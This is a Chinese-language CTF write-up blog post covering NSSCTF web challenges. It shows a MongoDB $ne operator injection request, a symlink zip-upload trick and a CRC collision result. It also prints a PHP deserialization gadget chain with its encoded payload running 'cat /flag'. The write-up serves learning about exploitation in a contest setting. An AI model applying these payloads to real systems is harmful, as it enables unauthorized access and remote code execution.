---
title: NSS4th-wp
seo_title: NSSCTF 四周年赛 Web 题解：注入、上传与 CRC 校验
date: 2025-08-24 19:10:58
cover: /images/27.PNG
description: "记录 NSSCTF 四周年赛的 Web 题解，围绕 MongoDB 注入、文件上传、CRC 校验与文件系统题目整理关键分析过程。"
categories:
  - CTF
tags:

  - CTF-wp
---

## siginin

MongoDB注入 

```Plain
POST /search HTTP/1.1
Host: node9.anna.nssctf.cn:28628
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/107.0.5304.88 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9
Referer: http://node9.anna.nssctf.cn:28628/
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9
Cookie: Hm_lvt_648a44a949074de73151ffaa0a832aec=1754295247
Connection: close
Content-Length: 73
Content-Type:application/json

{
    "title": { "$ne":  null },
    "author": { "$ne": null }
}
```

## ez_upload

传文件发现什么东西都没回显 提示上传zip

尝试 软链接 参考文章 https://blog.csdn.net/qq_44640313/article/details/130968721

依次上传1.zip和2.zip

![img](/images/wweweewqewqewqew.jpg)

访问创造的1.php

![img](/images/nmcxmxzmc.jpg)

phpinfo环境变量有一个flag 这里/flag也有一个 出题不删环境变量qaq

## ez_crc

crc碰撞

问ai ai写脚本 最后给出一个 Po_QyFcIoCVviMA

![img](/images/kjkjlhgkjlghg.jpg)

## [mpga]filesystem

下载文件www.zip 里面有源码

反序列化 rce即可

```Java
<?php

class ApplicationContext{
    public $contextName; 
}

class ContentProcessor{
    private $processedContent; 
    public $callbackFunction = "system";   

    public function __construct(){
    
        $this->processedContent = new FunctionInvoker();
    }
}

class FileManager{
    public $targetFile; 
    public $responseData;

}

class FunctionInvoker{
    public $functionName; 
    public $functionArguments; 
}

$a = new ApplicationContext();
$a -> contextName = new FileManager();
$a -> contextName -> targetFile = new ContentProcessor();
echo urlencode(serialize($a));
//O%3A18%3A%22ApplicationContext%22%3A1%3A%7Bs%3A11%3A%22contextName%22%3BO%3A11%3A%22FileManager%22%3A2%3A%7Bs%3A10%3A%22targetFile%22%3BO%3A16%3A%22ContentProcessor%22%3A2%3A%7Bs%3A34%3A%22%00ContentProcessor%00processedContent%22%3BO%3A15%3A%22FunctionInvoker%22%3A2%3A%7Bs%3A12%3A%22functionName%22%3BN%3Bs%3A17%3A%22functionArguments%22%3BN%3B%7Ds%3A16%3A%22callbackFunction%22%3Bs%3A6%3A%22system%22%3B%7Ds%3A12%3A%22responseData%22%3BN%3B%7D%7D
file_to_check=O%3A18%3A%22ApplicationContext%22%3A1%3A%7Bs%3A11%3A%22contextName%22%3BO%3A11%3A%22FileManager%22%3A2%3A%7Bs%3A10%3A%22targetFile%22%3BO%3A16%3A%22ContentProcessor%22%3A2%3A%7Bs%3A34%3A%22%00ContentProcessor%00processedContent%22%3BO%3A15%3A%22FunctionInvoker%22%3A2%3A%7Bs%3A12%3A%22functionName%22%3BN%3Bs%3A17%3A%22functionArguments%22%3BN%3B%7Ds%3A16%3A%22callbackFunction%22%3Bs%3A6%3A%22system%22%3B%7Ds%3A12%3A%22responseData%22%3BN%3B%7D%7D&submit_md5=1&method=performWriteOperation&var=processedContent&cmd=cat /flag
```

